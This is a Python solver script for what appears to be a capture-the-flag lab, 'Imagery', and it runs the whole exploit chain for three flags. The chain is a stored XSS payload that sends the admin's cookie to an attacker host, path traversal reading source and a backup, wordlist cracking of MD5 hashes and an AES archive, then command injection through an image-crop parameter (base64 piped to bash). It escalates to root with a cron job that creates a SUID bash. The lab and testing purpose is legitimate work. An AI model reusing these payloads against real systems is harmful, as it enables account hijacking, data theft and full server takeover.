#!/usr/bin/env python3
"""Independent non-root player E2E for the complete three-Flag Imagery path."""
from __future__ import annotations

import base64
import hashlib
import http.server
import json
import os
import re
import shlex
import struct
import tempfile
import threading
import urllib.parse
import zipfile
import zlib
from pathlib import Path

import pyAesCrypt
import requests

BASE = os.environ.get("TARGET_URL", "http://imagery-target:8000").rstrip("/")
ATTACKER_HOST = "imagery-attacker"
WORDLIST = Path("/attack/wordlist.txt")
EXPECTED_WEB = os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
STAGE = os.environ.get("IMAGERY_STAGE", "integrated")
if STAGE not in {"web", "integrated"}:
    raise SystemExit("IMAGERY_STAGE must be web or integrated")
callback_event = threading.Event()
callback_value = {"cookie": None}


class CallbackHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlsplit(self.path)
        if parsed.path == "/cookie":
            callback_value["cookie"] = urllib.parse.parse_qs(parsed.query).get("value", [None])[0]
            callback_event.set()
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_):
        pass


def start_callback_server():
    server = http.server.ThreadingHTTPServer(("0.0.0.0", 9090), CallbackHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def recover_md5(password_hash: str) -> str:
    for candidate in WORDLIST.read_text(encoding="utf-8").splitlines():
        if hashlib.md5(candidate.encode()).hexdigest() == password_hash:
            return candidate
    raise AssertionError("The known account hash was not recovered from the offline wordlist")


def recover_backup_password(encrypted_path: Path, output_path: Path) -> str:
    for candidate in WORDLIST.read_text(encoding="utf-8").splitlines():
        output_path.unlink(missing_ok=True)
        try:
            pyAesCrypt.decryptFile(str(encrypted_path), str(output_path), candidate, 64 * 1024)
            return candidate
        except Exception:
            continue
    raise AssertionError("The pyAesCrypt archive password was not recovered")


def read_admin_file(session: requests.Session, relative_path: str) -> bytes:
    response = session.get(BASE + "/admin/get_system_log", params={"log_identifier": relative_path}, timeout=20)
    response.raise_for_status()
    return response.content


def trigger_crop_command(player: requests.Session, image_id: str, script: str, timeout: int = 30) -> None:
    encoded = base64.b64encode(script.encode("utf-8")).decode("ascii")
    injection = "0; echo " + encoded + " | base64 -d | bash; #"
    response = player.post(
        BASE + "/apply_visual_transform",
        json={
            "imageId": image_id,
            "transformType": "crop",
            "params": {"x": injection, "y": "0", "width": "1", "height": "1"},
        },
        timeout=timeout,
    )
    response.raise_for_status()


def get_static_text(path: str, timeout: int = 20) -> str:
    response = requests.get(BASE + "/static/" + path, timeout=timeout)
    response.raise_for_status()
    return response.text.strip()


def main() -> None:
    print("[0/8] Smoke-check the real single-page application, forms, assets and health")
    landing = requests.get(BASE + "/", timeout=15)
    landing.raise_for_status()
    assert 'id="loginForm"' in landing.text
    assert 'id="registerForm"' in landing.text
    for asset in ("app.css", "app.js"):
        response = requests.get(BASE + "/static/" + asset, timeout=15)
        response.raise_for_status()
        assert response.content
    health = requests.get(BASE + "/healthz", timeout=15)
    health.raise_for_status()
    assert health.json().get("status") == "ok"
    print("PASS: public SPA, login/register forms, CSS, JavaScript and health endpoint")

    for name, value in (("Web", EXPECTED_WEB), ("User", EXPECTED_USER), ("Root", EXPECTED_ROOT)):
        if not re.fullmatch(r"TTP\{[a-z2-7]{16}\}", value):
            raise SystemExit(f"{name} Flag format is invalid")

    callback_server = start_callback_server()
    try:
        print("[1/8] Register a normal account and submit a stored bug report")
        player = requests.Session()
        response = player.post(BASE + "/register", json={"username": "student@imagery.lab", "password": "studentpass"}, timeout=20)
        response.raise_for_status()
        response = player.post(BASE + "/login", json={"username": "student@imagery.lab", "password": "studentpass"}, timeout=20)
        response.raise_for_status()
        payload = (
            '<img src=x onerror="new Image().src=\'http://' + ATTACKER_HOST +
            ':9090/cookie?value=\'+encodeURIComponent(document.cookie)">'
        )
        response = player.post(BASE + "/report_bug", json={"name": "Gallery rendering issue", "details": payload}, timeout=20)
        response.raise_for_status()

        print("[2/8] Wait for the real administrator Chromium session to execute the stored XSS")
        if not callback_event.wait(90):
            raise AssertionError("Administrator browser did not execute the submitted report")
        match = re.search(r"(?:^|;\s*)session=([^;]+)", callback_value["cookie"] or "")
        if not match:
            raise AssertionError("The browser callback did not contain the Flask session cookie")
        admin_session = requests.Session()
        admin_session.cookies.set("session", match.group(1))
        response = admin_session.get(BASE + "/admin/bug_reports", timeout=20)
        response.raise_for_status()
        reports = response.json()["bug_reports"]
        assert response.json()["success"] is True
        assert any(EXPECTED_WEB in report.get("details", "") for report in reports), "Admin review did not disclose the Web Flag"
        print("PASS: stored XSS -> admin session -> seeded audit record -> Web Flag")
        if STAGE == "web":
            print("PASS: Image Gallery Web Challenge completed on its own fresh target; stopped after the Web Flag")
            return

        print("[3/8] Use the administrative log-download traversal to read source and live JSON data")
        edit_source = read_admin_file(admin_session, "../../../../home/web/web/api_edit.py").decode("utf-8", "replace")
        assert "shell=True" in edit_source and "apply_visual_transform" in edit_source
        database = read_admin_file(admin_session, "../../../../home/web/web/db.json").decode("utf-8", "replace")
        live_data = json.loads(database)
        testuser = next(user for user in live_data["users"] if user["username"] == "testuser@imagery.lab")
        testuser_password = recover_md5(testuser["password"])
        assert testuser_password == "iambatman"

        print("[4/8] Download the real encrypted backup through the same file-read flaw and recover mark")
        with tempfile.TemporaryDirectory() as temporary:
            encrypted = Path(temporary) / "web_20250806_120723.zip.aes"
            decrypted = Path(temporary) / "backup.zip"
            encrypted.write_bytes(read_admin_file(admin_session, "../../../../var/backup/web_20250806_120723.zip.aes"))
            backup_password = recover_backup_password(encrypted, decrypted)
            assert backup_password == "bestfriends"
            with zipfile.ZipFile(decrypted) as archive:
                backup_data = json.loads(archive.read("db.json"))
            mark = next(user for user in backup_data["users"] if user["username"] == "mark@imagery.lab")
            mark_password = recover_md5(mark["password"])
            assert mark_password == "supersmash"

        print("[5/8] Authenticate as testuser, upload a real image and execute the crop command")
        response = player.post(BASE + "/login", json={"username": "testuser@imagery.lab", "password": testuser_password}, timeout=20)
        response.raise_for_status()
        def png_chunk(kind: bytes, data: bytes) -> bytes:
            checksum = zlib.crc32(kind + data) & 0xffffffff
            return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", checksum)

        png = (
            bytes.fromhex("89504e470d0a1a0a")
            + png_chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 6, 0, 0, 0))
            + png_chunk(b"IDAT", zlib.compress(bytes.fromhex("00000000ff")))
            + png_chunk(b"IEND", b"")
        )
        response = player.post(
            BASE + "/upload_image",
            files={"image": ("sample.png", png, "image/png")},
            data={"title": "Sample image", "description": "A normal uploaded image", "group": "My Images"},
            timeout=20,
        )
        if not response.ok:
            raise AssertionError(f"Image upload failed ({response.status_code}): {response.text}")
        image_id = response.json()["image"]["id"]
        gallery = player.get(BASE + "/images", timeout=20)
        gallery.raise_for_status()
        assert any(image["id"] == image_id for image in gallery.json()["images"])
        user_script = (
            "set -eu\n"
            "id -un > /home/web/web/static/command-user.txt\n"
            "printf '%s\\n' " + shlex.quote(mark_password) +
            " | su - mark -c 'cat /home/mark/user.txt' > /home/web/web/static/user-proof.txt\n"
        )
        trigger_crop_command(player, image_id, user_script)
        assert get_static_text("command-user.txt") == "web"
        assert get_static_text("user-proof.txt") == EXPECTED_USER
        print("PASS: ImageMagick shell=True command injection -> web -> su mark -> User Flag")

        print("[6/8] Reset Charcol using mark's real system password")
        reset_inner = "printf '%s\\n' " + shlex.quote(mark_password) + " | sudo charcol -R"
        reset_script = (
            "set -eu\n"
            "printf '%s\\n' " + shlex.quote(mark_password) +
            " | su - mark -c " + shlex.quote(reset_inner) +
            " > /home/web/web/static/charcol-reset.log 2>&1\n"
        )
        trigger_crop_command(player, image_id, reset_script)
        assert "application password has been reset" in get_static_text("charcol-reset.log")
        print("PASS: sudo NOPASSWD charcol reset verifies mark's /etc/shadow password")

        print("[7/8] Enter no-password mode and create a real root cron job")
        setup_inner = "printf '\\n\\nyes\\n' | sudo charcol shell"
        auto_line = 'auto add --schedule "* * * * *" --command "cp /bin/bash /var/tmp/ttp-bash && chmod 4755 /var/tmp/ttp-bash" --name "ttp-root"'
        auto_inner = "printf '%s\\n' " + " ".join(shlex.quote(item) for item in (auto_line, mark_password, "exit")) + " | sudo charcol shell"
        root_setup_script = (
            "set -eu\n"
            "printf '%s\\n' " + shlex.quote(mark_password) +
            " | su - mark -c " + shlex.quote(setup_inner) +
            " > /home/web/web/static/charcol-setup.log 2>&1\n"
            "printf '%s\\n' " + shlex.quote(mark_password) +
            " | su - mark -c " + shlex.quote(auto_inner) +
            " > /home/web/web/static/charcol-auto.log 2>&1\n"
        )
        trigger_crop_command(player, image_id, root_setup_script)
        assert "no password" in get_static_text("charcol-setup.log").lower()
        assert "added successfully" in get_static_text("charcol-auto.log").lower()
        print("PASS: Charcol no-password mode -> actual root crontab job")

        print("[8/8] Wait for the real root cron job and retrieve the exact Root Flag")
        root_finish_script = (
            "set -eu\n"
            "for i in $(seq 1 85); do if [ -u /var/tmp/ttp-bash ]; then break; fi; sleep 1; done\n"
            "test -u /var/tmp/ttp-bash\n"
            "/var/tmp/ttp-bash -p -c 'cat /root/root.txt' > /home/web/web/static/root-proof.txt\n"
        )
        trigger_crop_command(player, image_id, root_finish_script, timeout=110)
        assert get_static_text("root-proof.txt") == EXPECTED_ROOT
        print("PASS: root cron -> SUID Bash -> exact Root Flag")
        print("PASS: all three retrieved Flags match the immutable release manifest and Challenge answers")
    finally:
        callback_server.shutdown()


if __name__ == "__main__":
    main()
